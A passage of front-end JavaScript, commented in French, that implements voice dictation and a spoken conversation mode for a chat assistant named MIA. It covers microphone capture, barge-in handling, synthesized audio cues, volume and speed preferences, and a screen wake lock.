            setPending(Math.max(0, pending - 1));
            if (!ok || !data.ok) {
                if (failed) return;
                failed = true;
                if (handleQuotaExceededPayload(data)) { stopRecording({ discard: true }); return; }
                fail(data.error || t('Voxtral n\'a pas pu transcrire la dictée.'), data.llm_error || null);
                stopRecording({ discard: true });
                return;
            }
            const text = String(data.text || '').trim();
            if (!text) return;
            opts.onCompleted?.((emitted ? ' ' : '') + text);
            emitted = true;
        });
    }

    function drain() { cutter.take().forEach(send); }

    function teardownAudio() {
        clearTimeout(silenceTimer);
        silenceTimer = null;
        try { if (proc) proc.onaudioprocess = null; proc?.disconnect(); } catch (_) {}
        try { source?.disconnect(); } catch (_) {}
        try { stream?.getTracks().forEach(piste => piste.stop()); } catch (_) {}
        try { audioCtx?.close(); } catch (_) {}
        stream = audioCtx = source = proc = null;
    }

    async function startRecording() {
        if (recording || connecting) return false;
        connecting = true;
        emitState();
        gen++; failed = false; emitted = false; heard = false;
        setPending(0);
        // Contexte audio créé DANS le geste (Safari n'en démarre pas un autre).
        try {
            const Ctx = window.AudioContext || window.webkitAudioContext;
            audioCtx = new Ctx();
        } catch (_) {
            connecting = false; emitState();
            fail(t('Ce navigateur ne permet pas d\'enregistrer le micro.'));
            return false;
        }
        try {
            stream = await navigator.mediaDevices.getUserMedia({
                audio: { echoCancellation: true, noiseSuppression: true, autoGainControl: true },
            });
            await audioCtx.resume();
        } catch (_) {
            teardownAudio();
            connecting = false; emitState();
            fail(t('Accès au micro refusé.'));
            return false;
        }
        cutter = VoxtralCut.cutter();
        source = audioCtx.createMediaStreamSource(stream);
        // ScriptProcessor : disponible partout (Safari compris), sans module
        // à servir. Sa sortie reste muette (aucun écho dans les haut-parleurs).
        proc = audioCtx.createScriptProcessor(4096, 1, 1);
        proc.onaudioprocess = (ev) => {
            if (!recording) return;
            const voiced = cutter.push(ev.inputBuffer.getChannelData(0), audioCtx.sampleRate);
            if (voiced && !heard) { heard = true; clearTimeout(silenceTimer); }
            drain();
        };
        source.connect(proc);
        proc.connect(audioCtx.destination);

        recording = true;
        connecting = false;
        emitState();
        opts.onStarted?.();
        silenceTimer = setTimeout(() => {
            if (recording && !heard) {
                showToast(t('Dictée : aucun texte reçu. Vérifiez que le micro capte du son.'), 'error');
            }
        }, SILENCE_MS);
        return true;
    }

    /**
     * Arrêt. La phrase en cours part (son texte arrive juste après) ;
     * `discard` (message envoyé, refus) abandonne aussi ce qui est en route :
     * un texte qui arriverait après l'envoi tomberait dans un champ vidé.
     */
    function stopRecording(o = {}) {
        if (!recording && !connecting) {
            if (o.discard) { gen++; setPending(0); }
            return;
        }
        recording = false;
        connecting = false;
        if (cutter && !o.discard) { cutter.flush(); drain(); }
        if (o.discard) { gen++; setPending(0); }
        teardownAudio();
        emitState();
        opts.onStopped?.();
    }

    return {
        start: startRecording,
        stop: stopRecording,
        isRecording: () => recording,
        isConnecting: () => connecting,
        isPending: () => pending > 0,
        model: () => 'voxtral',
    };
}

/* =========================================================
   Dictée vocale — la voix s'écrit dans le champ de saisie
   ========================================================= */
(() => {
    const micBtn = document.getElementById('micBtn');
    if (!micBtn) return; // aucun moteur de dictée utilisable → bouton absent
    // Moteur choisi par l'administrateur (Dictation, côté serveur) : OpenAI
    // Realtime (texte au fil de la parole) ou Voxtral (phrase par phrase).
    const engine = micBtn.dataset.engine === 'mistral' ? 'mistral' : 'openai';
    let lastApplied = null;   // dernier texte posé par la dictée (Voxtral : arrivée tardive)

    let recording = false;    // miroir de l'état du socle, pour les libellés
    let baseBefore = '';
    let baseAfter  = '';
    let finalText  = '';
    let deltaText  = '';

    function setMicLoading(on) {
        micBtn.classList.toggle('mic-loading', on);
        micBtn.title = on
            ? t('Connexion du micro…')
            : (recording ? t('Arrêter la dictée') : t('Dicter le message'));
    }

    // Voxtral : des phrases sont en cours de transcription (le texte arrive
    // une à deux secondes après la pause) — rien dans le champ, un signe
    // sur le bouton.
    function setMicPending(n) {
        micBtn.classList.toggle('mic-transcribing', n > 0);
        if (n > 0 && !recording) micBtn.title = t('Transcription en cours…');
        else if (!recording) micBtn.title = t('Dicter le message');
    }

    function setMicUi(on) {
        recording = on;
        micBtn.classList.toggle('mic-recording', on);
        micBtn.title = on ? t('Arrêter la dictée') : t('Dicter le message');
        // Quand le micro n'enregistre plus, le texte dicté repasse entièrement
        // en normal (plus d'italique « en cours de dictée »).
        if (!on) {
            msgInput.classList.remove('mic-transcribed');
        }
    }

    // Voxtral : une phrase peut arriver APRÈS l'arrêt, quand la personne a
    // déjà retouché le champ — elle s'ajoute alors à la fin de ce qui y est,
    // sans réécrire la retouche (le texte déjà dicté fait partie du champ).
    function rebaseIfEdited() {
        if (engine === 'mistral' && lastApplied !== null && msgInput.value !== lastApplied) {
            baseBefore = msgInput.value;
            baseAfter  = '';
            finalText  = '';
            deltaText  = '';
        }
    }

    function applyTranscript() {
        const inserted = (finalText + deltaText).replace(/\s+/g, ' ').trim();
        const sep = baseBefore && !/\s$/.test(baseBefore) && inserted ? ' ' : '';
        msgInput.value = baseBefore + sep + inserted + baseAfter;
        lastApplied = msgInput.value;
        msgInput.classList.add('mic-transcribed');
        msgInput.dispatchEvent(new Event('input', { bubbles: true }));
    }

    function clearItalicOnUserEdit() {
        // Listener attaché une seule fois pour toute la durée de vie du bouton.
        if (clearItalicOnUserEdit._attached) return;
        clearItalicOnUserEdit._attached = true;
        msgInput.addEventListener('beforeinput', () => {
            msgInput.classList.remove('mic-transcribed');
        });
    }

    const createTranscriber = engine === 'mistral' ? createVoxtralTranscriber : createRealtimeTranscriber;
    const transcriber = createTranscriber({
        purpose: 'dictation',
        onPending: setMicPending,
        onState: ({ connecting, recording: on }) => {
            setMicUi(on);
            setMicLoading(connecting);
        },
        onStarted: () => {
            // Si le textarea n'a pas le focus (cas le plus courant — l'utilisateur
            // vient de cliquer sur le bouton micro), on append à la fin du
            // contenu existant. Sinon on respecte la position du curseur.
            const inTextarea = document.activeElement === msgInput;
            const insertStart = inTextarea
                ? (msgInput.selectionStart ?? msgInput.value.length)
                : msgInput.value.length;
            baseBefore = msgInput.value.slice(0, insertStart);
            baseAfter  = msgInput.value.slice(insertStart);
            finalText  = '';
            deltaText  = '';
            lastApplied = null;
            clearItalicOnUserEdit();
            msgInput.classList.add('mic-transcribed');
        },
        onDelta: (delta) => {
            deltaText += delta;
            applyTranscript();
        },
        onCompleted: (transcript) => {
            rebaseIfEdited();
            finalText += transcript;
            deltaText = '';
            applyTranscript();
        },
    });

    function stopRecording() { transcriber.stop(); }
    // Exclusion mutuelle avec la conversation vocale (un seul micro à la fois).
    window.stopDictation = stopRecording;

    micBtn.addEventListener('click', () => {
        if (transcriber.isConnecting()) return;   // connexion en cours : on ignore les clics
        if (transcriber.isRecording()) {
            stopRecording();
        } else {
            window.stopVoiceChat?.();
            transcriber.start();
        }
    });

    // Stoppe automatiquement la dictée dès qu'un message est envoyé.
    // Couvre les deux chemins d'envoi : clic sur "Envoyer" (#sendBtn) ET
    // submit clavier (Entrée). On utilise capture=true sur submit pour
    // garantir l'arrêt même si le handler du formulaire stop la propagation.
    // Voxtral : ce qui est encore en route est abandonné (`discard`) — un
    // texte arrivé après l'envoi tomberait dans un champ vidé.
    const stopOnSend = () => {
        if (transcriber.isRecording() || transcriber.isPending?.()) transcriber.stop({ discard: true });
    };
    sendBtn?.addEventListener('click', stopOnSend);
    document.getElementById('chatForm')?.addEventListener('submit', stopOnSend, true);
})();

/* =========================================================
   Conversation vocale — écouter → envoyer → MIA répond → lire
   Chaque tour est un message ORDINAIRE (assistant, bases,
   connecteurs, quota : le pipeline du chat, rien de parallèle) ;
   seule la réponse est lue à voix haute — PENDANT qu'elle s'écrit,
   dès sa première phrase (POST /jobs/{id}/speak, cf. « Lecture en
   direct »). Repères sonores (WAV synthétisés ici, aucun fichier à servir) et
   annonces parlées des actions (GET /chat/voice/cue, audio en cache),
   tous joués par le MÊME élément audio, en file : jamais deux sons à
   la fois, jamais un son pendant que le micro attend un message.

   Ce que l'on DIT n'est pas toujours un message (reconnaissance :
   voice-commands.js, pure et testée) :
     - un ordre pour la carte en attente — « approuve », « envoie-le »,
       « plus court », « confirme » — actionne le MÊME code que le clic
       (runVoiceCardCommand), et MIA dit ce qui s'est passé ;
     - « stop » PENDANT la lecture fait taire MIA et lui rend l'écoute
       (interruption à la voix : le micro reste alors ouvert pendant
       qu'elle lit — réglage par appareil, cf. bargeIn). Sa voix BAISSE
       dès que l'on commence à parler, sans attendre la transcription
       (cf. « Voix baissée dès que l'on parle ») ; Espace, Échap, un
       toucher sur le bandeau ou le bouton du casque l'interrompent aussi.
       Pendant la lecture, le micro part vers une SECONDE session Realtime,
       au silence court : « stop » y est compris en moins d'une seconde
       (cf. « L'oreille de la lecture ») ;
     - « active Gmail », « coupe l'agenda » allument ou éteignent un
       connecteur relié (les autres s'activent à la demande, cf.
       « Connecteurs ») ; « lis-le » fait lire la carte en attente ;
     - « au revoir » termine la conversation.
   ========================================================= */
(() => {
    const btn = document.getElementById('voiceChatBtn');
    if (!btn) return; // réglage coupé, ou aucune IA vocale utilisable → bouton absent

    // Impossible avec l'IA vocale en vigueur (Voxtral sans clé OpenAI) : ni
    // session ni micro. Le bouton garde sa pastille rouge, et le clic — seul
    // moyen de lire la raison au doigt — la dit, sans rien tenter.
    if (btn.dataset.voiceBlocked === '1') {
        btn.addEventListener('click', () => {
            showToast(btn.dataset.issueMessage || '', 'error', { title: btn.dataset.issueTitle || '' });
        });
        return;
    }

    // Titre au repos : il porte la raison d'une pastille non bloquante
    // (crédit OpenAI épuisé), à retrouver quand la conversation se termine.
    const idleTitle = btn.title;

    const bar       = document.getElementById('voiceChatBar');
    const barStatus = document.getElementById('voiceChatStatus');
    const barLive   = document.getElementById('voiceChatLive');
    const barSkip   = document.getElementById('voiceChatSkip');
    const barEnd    = document.getElementById('voiceChatEnd');
    const volWrap   = document.getElementById('voiceChatVolumeWrap');
    const volInput  = document.getElementById('voiceChatVolume');
    const lengthSel = document.getElementById('voiceChatLength');
    const bargeBtn  = document.getElementById('voiceChatBargeIn');
    const barSources = document.getElementById('voiceChatSources');

    // Reconnaissance des ordres dits à voix haute (voice-commands.js). Absente
    // (script non chargé) : la conversation marche comme avant — tout ce qui
    // est dit est un message, et rien n'interrompt la lecture à la voix.
    const VC = window.MiaVoiceCommands || null;

    // off | connecting | listening | sending | thinking | speaking | acting
    // (acting : un ordre dit à voix haute s'exécute sur une carte en attente)
    let mode = 'off';
    let turnText   = '';    // transcription du tour en cours
    let turnConvId = null;  // fil du tour envoyé : les évènements des autres fils sont ignorés
    let turnSeq    = 0;     // numéro de tour : un son ou une annonce d'un tour passé ne joue jamais
    let speakSeq   = 0;     // numéro de lecture : une lecture périmée ne rend jamais la main
    let speakAbort = null;  // téléchargements audio en cours
    let playResolve = null; // résout la lecture en cours (fin naturelle, Passer, Terminer)
    let bargeMicOpen  = false; // micro ouvert PENDANT la lecture : à relâcher avant de redonner la parole
    let bargeEar      = null;  // session qui tient ce micro : l'oreille de la lecture (interrupter), à défaut la session d'écoute
    let interrupterTries = 0;  // ouvertures tentées de l'oreille de la lecture pendant cette conversation
    // Tours commencés dans l'oreille de la lecture et pas encore transcrits
    // (tour → rang d'arrivée), et ce qui est dit dans la foulée d'un « stop »
    // (cf. « La suite d'un stop »).
    const earBusy = new Map();
    let earOrder  = 0;
    let suite     = null;
    const SUITE_GRACE_MS = 400;   // après « stop » : le temps qu'une parole enchaînée se signale
    const SUITE_GAP_MS   = 700;   // silence qui clôt la suite (le silence court de l'oreille coupe aux virgules)
    const SUITE_MAX_MS   = 12000; // au-delà, la suite part avec ce qui est déjà transcrit
    // Réponse du tour, lue PENDANT qu'elle s'écrit (cf. « Lecture en direct ») :
    let turnJobId   = null;  // sa génération — ses évènements, et eux seuls, pilotent la lecture
    let turnStream  = null;  // état de son flux (le texte déjà écrit sert à reconnaître un écho)
    let turnOutcome = null;  // comment elle s'est terminée (mia:chat-turn-ended), null tant qu'elle s'écrit
    let readerDone  = true;  // la lecture est finie, ou n'a jamais commencé
    let readerSpoke = false; // MIA a commencé à la lire à voix haute
    let liveWaiting = false; // la lecture attend la suite du texte (les tics reprennent)
    // Voix baissée pendant que l'on parle par-dessus MIA (cf. « Voix baissée
    // dès que l'on parle »). Déclaré ici : le curseur de volume le consulte.
    const HUSH_LEVEL      = 0.18;  // part du volume gardée dès que l'on parle
    const HUSH_PAUSE_MS   = 700;   // on parle toujours : MIA se tait tout à fait
    const HUSH_VERDICT_MS = 3500;  // on s'est tu et aucun texte n'arrive : la voix reprend
    const HUSH_MAX_MS     = 9000;  // filet : jamais baissée plus longtemps
    const HUSH_MISSES_MAX = 3;     // fausses alertes tolérées par conversation
    let hush = null;         // { itemId, volume, paused, pauseTimer, endTimer }
    let hushMisses = 0;      // paroles entendues pendant la lecture qui n'étaient pas un « stop »
    let cardReading = false; // MIA lit une carte en attente (« lis-le »)

    // UN SEUL élément audio, débloqué au clic (geste utilisateur) par un WAV
    // muet : iOS refuse un play() lancé plus tard hors geste, sauf sur un
    // élément qui a déjà joué dans un geste.
    const player = new Audio();
    player.preload = 'auto';
    const SILENT_WAV = 'data:audio/wav;base64,UklGRiQAAABXQVZFZm10IBAAAAABAAEAQB8AAIA+AAACABAAZGF0YQAAAAA=';
    function unlockAudio() {
        try {
            player.src = SILENT_WAV;
            const p = player.play();
            if (p && typeof p.catch === 'function') p.catch(() => {});
        } catch (_) {}
    }

    // ---- Volume ----------------------------------------------------------
    // Réglé par un curseur, mémorisé par compte (navigateur partagé). Sur
    // iOS, `volume` est en LECTURE SEULE (toujours 1) : le curseur n'y
    // servirait à rien, il est masqué — ce sont les boutons de l'appareil
    // qui règlent, et la voix passe par le haut-parleur parce que le micro
    // est RELÂCHÉ pendant la lecture (cf. releaseMic). Le curseur vaut pour
    // tous les sons : voix, repères, annonces (un seul élément).
    const VOICE_PREFS_KEY = 'voicePrefs:' + (window.CURRENT_USER_ID ?? 'anon');
    function readVoicePrefs() {
        try { return JSON.parse(localStorage.getItem(VOICE_PREFS_KEY) || '{}') || {}; } catch (_) { return {}; }
    }
    function writeVoicePrefs(patch) {
        try { localStorage.setItem(VOICE_PREFS_KEY, JSON.stringify(Object.assign(readVoicePrefs(), patch))); } catch (_) {}
    }
    function volumeIsWritable() {
        try {
            player.volume = 0.5;
            const ok = Math.abs(player.volume - 0.5) < 0.01;
            player.volume = 1;
            return ok;
        } catch (_) { return false; }
    }
    // Là où le volume se règle, la voix peut aussi BAISSER quand on parle
    // par-dessus ; ailleurs (iOS), elle se met en pause.
    const canDuck = volumeIsWritable();
    function applyVolume(percent) {
        const level = Math.min(100, Math.max(0, Math.round(Number(percent) || 0)));
        // Voix baissée en ce moment : le nouveau réglage vaudra à la reprise.
        if (hush) hush.volume = level / 100;
        try { player.volume = (level / 100) * (hush && canDuck ? HUSH_LEVEL : 1); } catch (_) {}
        if (volInput && String(volInput.value) !== String(level)) volInput.value = String(level);
        return level;
    }
    if (volWrap && volInput) {
        if (!canDuck) {
            volWrap.hidden = true;
        } else {
            const saved = Number(readVoicePrefs().volume);
            applyVolume(Number.isFinite(saved) ? saved : 100);
            volInput.addEventListener('input', () => applyVolume(volInput.value));
            volInput.addEventListener('change', () => writeVoicePrefs({ volume: applyVolume(volInput.value) }));
        }
    }

    // ---- Vitesse de lecture et longueur des réponses ---------------------
    // Deux réglages du COMPTE (users.voice_rate / voice_length), servis par le
    // gabarit et modifiables ici comme dans Réglages → Préférences IA : une
    // seule source, écrite par POST /settings/voice.
    //
    // La vitesse est appliquée par le lecteur (playbackRate) : rien n'est
    // re-synthétisé, donc rien n'est refacturé, et les annonces déjà en cache
    // restent valables. La longueur, elle, est une consigne que le SERVEUR
    // relit à chaque envoi — le front ne fait que l'afficher et l'écrire.
    const voicePrefs  = window.VOICE_PREFS || {};
    let voiceRate     = Number(voicePrefs.rate) > 0 ? Number(voicePrefs.rate) : 100;
    let voiceLength   = String(voicePrefs.length || '');

    function applyRate(player_, rate) {
        const value = Math.max(0.25, Math.min(4, (Number(rate) || 100) / 100));
        try {
            // `preservesPitch` garde la voix naturelle à vitesse élevée ; les
            // variantes préfixées couvrent les moteurs plus anciens.
            player_.preservesPitch = true;
            player_.mozPreservesPitch = true;
            player_.webkitPreservesPitch = true;
        } catch (_) {}
        try { player_.playbackRate = value; } catch (_) {}
    }

    // Le sélecteur n'écrit JAMAIS un état non enregistré : la liste revient à
    // la valeur que le serveur confirme (même règle que le sélecteur de bases
    // du composer), et reste figée le temps de l'aller-retour.
    if (lengthSel) {
        if (voiceLength) lengthSel.value = voiceLength;
        voiceLength = lengthSel.value;
        lengthSel.addEventListener('change', async () => {
            const wanted   = lengthSel.value;
            const previous = voiceLength;
            lengthSel.disabled = true;
            try {
                const fd = new FormData();
                fd.append('length', wanted);
                const r = await fetchWithSessionGuard('/settings/voice', {
                    method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
                });
                const data = await r.json().catch(() => ({}));
                if (!r.ok || !data.ok) throw new Error(data.error || t('HTTP {code}', { code: r.status }));
                voiceLength = String(data.length || wanted);
            } catch (e) {
                if (!(e && e.message === 'SESSION_EXPIRED')) {
                    showToast(t('Longueur des réponses non enregistrée : {raison}', { raison: e && e.message ? e.message : '' }), 'warning');
                }
                voiceLength = previous;
            } finally {
                lengthSel.value = voiceLength;
                lengthSel.disabled = false;
            }
        });
    }

    // Le bandeau vit DANS le formulaire du chat : une touche Entrée sur une de
    // ses commandes y déclencherait la soumission implicite du formulaire,
    // donc l'envoi du message en cours de frappe. On confisque cette touche-là
    // sur les deux commandes, sans rien changer au reste du clavier (flèches,
    // Échap, Tab continuent de piloter la liste).
    [lengthSel, volInput].forEach((commande) => {
        commande?.addEventListener('keydown', (ev) => {
            if (ev.key === 'Enter') ev.preventDefault();
        });
    });

    // ---- Interruption à la voix -----------------------------------------
    // Pendant que MIA lit sa réponse, dire « stop » (« arrête », « tais-toi »,
    // « attends »…) la fait taire et lui rend l'écoute. Cela suppose le micro
    // OUVERT pendant la lecture, et ce n'est pas gratuit :
    //  - les minutes de lecture deviennent aussi des minutes d'écoute ;
    //  - sur iPhone et iPad, une capture ouverte garde la session audio du
    //    système en mode « appel » : la voix de MIA y est moins forte, et les
    //    boutons de volume règlent alors le volume d'appel (cf. releaseMic).
    // D'où un réglage PAR APPAREIL (même mémoire que le volume), actif par
    // défaut partout sauf sur iOS, où le choix entre « interrompre à la voix »
    // et « entendre MIA à plein volume » revient à l'utilisateur. « Passer »
    // reste là dans les deux cas.
    const IS_IOS = /iP(hone|ad|od)/.test(navigator.userAgent || '')
        || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
    let bargeIn = (() => {
        if (!VC) return false;
        const saved = readVoicePrefs().bargeIn;
        return typeof saved === 'boolean' ? saved : !IS_IOS;
    })();
    function paintBargeIn() {
        if (!bargeBtn) return;
        bargeBtn.setAttribute('aria-pressed', bargeIn ? 'true' : 'false');
        bargeBtn.classList.toggle('is-on', bargeIn);
        bargeBtn.title = (bargeIn
            ? t('Interruption à la voix activée : pendant que MIA lit, dites « stop ». Le micro reste ouvert pendant la lecture.')
            : t('Interruption à la voix désactivée : le micro est coupé pendant que MIA lit.'))
            + (IS_IOS ? ' ' + t('Sur iPhone et iPad, la voix de MIA est moins forte tant que le micro est ouvert.') : '');
    }
    if (bargeBtn) {
        if (!VC) bargeBtn.hidden = true;
        paintBargeIn();
        bargeBtn.addEventListener('click', () => {
            bargeIn = !bargeIn;
            writeVoicePrefs({ bargeIn });
            paintBargeIn();
            syncBargeMic(); // le réglage peut basculer en pleine lecture
            // L'oreille de la lecture suit le réglage : ouverte avec lui, refermée avec lui.
            if (bargeIn) ensureInterrupter(); else stopInterrupter();
            // L'infobulle ne s'affiche pas au doigt : le nouvel état se dit aussi
            // en toutes lettres — avec, sur iOS, ce qu'il coûte à la voix.
            showToast(bargeBtn.title, 'info');
        });
    }

    // ---- Repères sonores -------------------------------------------------
    // Synthétisés en WAV (16 bits mono, 22 050 Hz) au premier usage, joués
    // comme n'importe quel audio : aucun fichier à servir, et le volume du
    // curseur s'applique. Trois repères, trois sens : « envoyé » (deux notes
    // montantes), « je vous écoute » (une note claire), « MIA travaille »
    // (un tic grave et discret, répété tant que la réponse se prépare, et
    // seulement quand rien d'autre ne joue).
    function synthWav(notes, gain) {
        const rate  = 22050;
        const total = notes.reduce((n, note) => n + Math.round(rate * note.ms / 1000), 0);
        const pcm   = new Int16Array(total);
        let i = 0;
        for (const note of notes) {
            const len  = Math.round(rate * note.ms / 1000);
            const fade = Math.max(1, Math.min(Math.floor(len / 2), Math.round(rate * 0.008)));
            for (let k = 0; k < len; k++, i++) {
                const env = Math.min(1, k / fade, (len - 1 - k) / fade);
                pcm[i] = Math.round(32767 * gain * env * Math.sin(2 * Math.PI * note.f * k / rate));
            }
        }
        const buf  = new ArrayBuffer(44 + pcm.length * 2);
        const view = new DataView(buf);
        const tag  = (offset, s) => { for (let k = 0; k < s.length; k++) view.setUint8(offset + k, s.charCodeAt(k)); };
        tag(0, 'RIFF'); view.setUint32(4, 36 + pcm.length * 2, true); tag(8, 'WAVE');
        tag(12, 'fmt '); view.setUint32(16, 16, true); view.setUint16(20, 1, true); view.setUint16(22, 1, true);
        view.setUint32(24, rate, true); view.setUint32(28, rate * 2, true); view.setUint16(32, 2, true); view.setUint16(34, 16, true);
        tag(36, 'data'); view.setUint32(40, pcm.length * 2, true);
        new Int16Array(buf, 44).set(pcm);
        return URL.createObjectURL(new Blob([buf], { type: 'audio/wav' }));
    }
    const EARCON_SPECS = {
        sent:   { notes: [{ f: 523.25, ms: 90 }, { f: 783.99, ms: 150 }], gain: 0.28 },
        listen: { notes: [{ f: 880, ms: 110 }], gain: 0.22 },
        tick:   { notes: [{ f: 392, ms: 55 }], gain: 0.13 },
    };
    const earconUrls = {};
    function earcon(name) {
        if (!earconUrls[name]) {
            try { earconUrls[name] = synthWav(EARCON_SPECS[name].notes, EARCON_SPECS[name].gain); } catch (_) { return null; }
        }
        return earconUrls[name];
    }

    // ---- File audio ------------------------------------------------------
    // Un seul son à la fois : chaque son attend le précédent, et un garde
    // (tour courant, état) décide au moment de jouer — un repère d'un tour
    // déjà terminé est simplement sauté. `busy` dit si un son joue (les tics
    // se taisent pendant une annonce).
    let chain = Promise.resolve();
    let busy  = 0;
    // `rate` vaut 100 par défaut : un repère sonore ne s'accélère JAMAIS avec
    // la voix — à 2×, un bip devient un clic, et il ne veut plus rien dire.
    // Seules la voix et les annonces suivent la vitesse choisie.
    function enqueueAudio(url, guard, rate) {
        const run = chain.then(async () => {
            if (!url || !guard()) return;
            busy++;
            try { await play(url, rate); } catch (_) {} finally { busy--; }
        });
        chain = run.catch(() => {});
        return run;
    }
    function drainAudio() { return chain; }

    // La réponse se fait attendre : MIA réfléchit, ou elle a lu ce qui était
    // écrit et la suite s'écrit encore (un outil travaille, par exemple).
    function awaitingReply() {
        return mode === 'thinking' || (mode === 'speaking' && liveWaiting);
    }
    // La réponse du tour occupe la parole : elle se prépare, ou MIA la lit.
    function replyAlive(seq) {
        return (mode === 'thinking' || mode === 'speaking') && seq === turnSeq;
    }

    // Tics « MIA travaille » : toutes les TICK_MS tant que la réponse se fait
    // attendre, jamais par-dessus la voix, une annonce ou un autre repère.
    const TICK_MS = 2800;
    let tickTimer = null;
    function startTicks() {
        stopTicks();
        const seq = turnSeq;
        tickTimer = setInterval(() => {
            if (!replyAlive(seq)) { stopTicks(); return; }
            if (busy > 0 || !awaitingReply()) return;
            enqueueAudio(earcon('tick'), () => awaitingReply() && seq === turnSeq);
        }, TICK_MS);
    }
    function stopTicks() { clearInterval(tickTimer); tickTimer = null; }

    // ---- Annonces parlées des actions -----------------------------------
    // Chaque action tracée pendant la réponse (recherche Internet, bases de
    // connaissances, cerveau MyBrain, connecteurs…) est dite à voix haute :
    // le serveur rend l'audio du libellé de la trace (GET /chat/voice/cue),
    // mis en cache là-bas après la première synthèse et ici pour la page.
    // Une action par type et par tour, quatre au plus (une longue chaîne
    // d'outils ne doit pas devenir une litanie) ; une action en échec ne
    // s'annonce pas (la réponse l'expliquera). Une action menée alors que MIA
    // a déjà commencé à lire s'annonce entre deux passages de sa voix : la
    // file audio ne joue jamais deux sons à la fois.
    const MAX_CUES_PER_TURN = 4;
    const cueCache = new Map(); // type → Promise<string|null> (URL blob:)
    let announced = new Set();
    function cueUrl(type) {
        if (cueCache.has(type)) return cueCache.get(type);
        const lang = (window.I18N && window.I18N.lang) || document.documentElement.lang || 'fr';
        const promise = (async () => {
            const r = await fetchWithSessionGuard(
                '/chat/voice/cue?type=' + encodeURIComponent(type) + '&lang=' + encodeURIComponent(lang),
                { method: 'GET' }
            );
            // Rien à dire (204), fonction coupée (403), quota (429) : définitif pour la page.
            if (r.status === 204 || r.status === 403 || r.status === 429) return null;
            if (!r.ok) throw new Error('cue HTTP ' + r.status);
            return URL.createObjectURL(await r.blob());
        })().catch((e) => {
            cueCache.delete(type); // un incident passager ne mute pas les annonces pour toute la page
            console.warn('[voice] cue unavailable', type, e && e.message);
            return null;
        });
        cueCache.set(type, promise);
        return promise;
    }
    // Les annonces les plus probables sont chargées dès le début de la
    // conversation : la première du tour joue sans attendre un aller-retour.
    const CUE_PREFETCH = ['web_search', 'searching_knowledge_bases', 'mybrain_search'];

    document.addEventListener('mia:chat-action', (ev) => {
        const d = ev.detail || {};
        const seq = turnSeq;
        if (!replyAlive(seq) || !isTurnEvent(d)) return;
        const action = d.action || {};
        const type = String(action.t || '');
        if (!type || action.ok === false) return;
        if (announced.has(type) || announced.size >= MAX_CUES_PER_TURN) return;
        announced.add(type);
        cueUrl(type).then((url) => {
            if (!url || !replyAlive(seq)) return;
            enqueueAudio(url, () => replyAlive(seq), voiceRate);
        });
    });

    // ---- Écran maintenu allumé -------------------------------------------
    // Sur un téléphone, une conversation vocale est faite de silences : MIA
    // réfléchit, MIA parle, on l'écoute sans toucher l'écran. Passé le délai
    // de mise en veille, l'appareil éteignait l'écran, le système suspendait
    // la page, et la conversation se coupait net. Un verrou d'écran (Screen
    // Wake Lock) est donc demandé tant que la conversation tourne — et rendu
    // dès qu'elle se termine : hors de ce mode, l'écran s'éteint comme
    // d'habitude (la dictée, courte et les yeux sur le champ, n'en a pas
    // besoin). Le navigateur relâche le verrou de lui-même quand la page est
    // masquée (autre application, écran verrouillé à la main) : il est
    // redemandé au retour si la conversation tourne encore. Verrou
    // indisponible (navigateur ancien, page non sécurisée) ou refusé
    // (économiseur de batterie) : la conversation marche, l'écran suit le
    // délai de l'appareil — jamais une erreur, une ligne en console.
    let wakeLock        = null;  // verrou en cours (WakeLockSentinel)
    let wakeLockWanted  = false; // vrai tant que la conversation tourne
    let wakeLockPending = false; // demande en cours : jamais deux à la fois
    let wakeLockNoted   = false; // indisponibilité signalée une fois par page

    function dropWakeLock(sentinel) {
        try {
            const p = sentinel.release();
            if (p && typeof p.catch === 'function') p.catch(() => {});
        } catch (_) {}
    }
    async function acquireWakeLock() {
        if (!wakeLockWanted || wakeLock || wakeLockPending || document.hidden) return;
        if (!navigator.wakeLock || typeof navigator.wakeLock.request !== 'function') {
            if (!wakeLockNoted) console.info('[voice] wake lock unavailable: the screen follows the device sleep delay');
            wakeLockNoted = true;
            return;
        }
        wakeLockPending = true;
        try {
            const sentinel = await navigator.wakeLock.request('screen');
            if (!wakeLockWanted) { dropWakeLock(sentinel); return; } // conversation finie pendant la demande
            wakeLock = sentinel;
            // Relâché par le navigateur (page masquée) : on le sait, et le
            // retour au premier plan le redemande.
            sentinel.addEventListener('release', () => { if (wakeLock === sentinel) wakeLock = null; });
        } catch (e) {
            console.warn('[voice] wake lock refused', e && e.message);
        } finally {
            wakeLockPending = false;
        }
    }
    function keepScreenAwake(on) {
        if (on) {
            if (wakeLockWanted) return;
            wakeLockWanted = true;
            acquireWakeLock();
            return;
        }
        wakeLockWanted = false;
        const sentinel = wakeLock;
        wakeLock = null;
        if (sentinel) dropWakeLock(sentinel);
    }
    document.addEventListener('visibilitychange', () => { if (!document.hidden) acquireWakeLock(); });

    // ---- État ------------------------------------------------------------
    function setLive(text) { if (barLive) barLive.textContent = text; }

    function setMode(next, statusText) {
        mode = next;
        const on = next !== 'off';
        voiceModeActive = on;
        keepScreenAwake(on); // l'écran reste allumé tant que la conversation tourne, et seulement alors
        bindMediaKeys(on);   // bouton du casque, touches média : interrompre MIA
        // Les cartes en attente affichent alors ce qui peut se DIRE (voiceHintHtml).
        document.body.classList.toggle('voice-chat-on', on);
        btn.classList.toggle('voice-on', on);
        btn.classList.toggle('voice-connecting', next === 'connecting');
        btn.classList.toggle('voice-listening', next === 'listening');
        btn.setAttribute('aria-pressed', on ? 'true' : 'false');
        btn.title = on ? t('Terminer la conversation vocale') : idleTitle;
        if (bar) {
            bar.hidden = !on;
            bar.classList.toggle('is-listening', next === 'listening');
            bar.classList.toggle('is-thinking', next === 'sending' || next === 'thinking' || next === 'acting');
            bar.classList.toggle('is-speaking', next === 'speaking');
            if (barStatus) barStatus.textContent = statusText || '';
            if (barSkip) barSkip.hidden = next !== 'speaking';
            // Pendant la lecture, tout le bandeau interrompt (cf. interruptNow).
            bar.title = next === 'speaking' ? t('Touchez le bandeau, ou appuyez sur Espace ou Échap, pour interrompre MIA') : '';
        }
        if (next !== 'listening') setLive('');
    }

    // ---- Tours de parole -------------------------------------------------
    // Chaque phrase entendue porte l'identifiant de son tour ; on note dans
    // quel état elle a COMMENCÉ. Une phrase commencée pendant que MIA lisait
    // n'est JAMAIS un message : c'est un ordre d'arrêt, ou rien (la voix de
    // MIA revenue par le micro, une remarque à un voisin) — y compris si elle
